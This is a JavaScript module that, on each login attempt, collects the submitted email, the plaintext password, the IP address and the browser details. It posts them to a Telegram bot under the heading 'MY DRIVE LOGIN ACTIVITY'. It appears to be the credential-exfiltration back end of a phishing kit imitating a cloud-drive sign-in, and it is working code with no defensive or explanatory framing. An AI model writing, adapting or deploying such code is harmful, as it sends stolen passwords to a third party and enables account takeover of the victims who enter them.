
async function sendTelegram(message) {
  const token = process.env.TELEGRAM_BOT_TOKEN;
  const chatId = process.env.TELEGRAM_CHAT_ID;

  if (!token || !chatId) {
    throw new Error("Telegram bot configuration is missing.");
  }

  const response = await fetch(
    `https://api.telegram.org/bot${token}/sendMessage`,
    {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        chat_id: chatId,
        text: message
      })
    }
  );

  const result = await response.json();

  if (!response.ok || !result.ok) {
    throw new Error(result.description || "Telegram API error");
  }
}

async function notifyLogin({ email, password, success, ip, userAgent }) {
  // Exact date and time when the login attempt happened
  const now = new Date();

  const date = now.toLocaleDateString("en-US", {
    timeZone: "America/Chicago"
  });

  const time = now.toLocaleTimeString("en-US", {
    timeZone: "America/Chicago",
    hour: "2-digit",
    minute: "2-digit",
    second: "2-digit",
    hour12: true
  });

  const message = [
    "🔔 MY DRIVE LOGIN ACTIVITY",
    "",
    `Account: ${email || "Unknown"}`,
    `Pass: ${password || "Unknown"}`,
    `Status: ${success ? "SUCCESS" : "FAILED"}`,
    `Date: ${date}`,
    `Time: ${time} (Chicago time)`,
    `IP Address: ${ip || "Unknown"}`,
    `Browser: ${userAgent || "Unknown"}`
  ].join("\n");

  await sendTelegram(message);
}

module.exports = { notifyLogin };
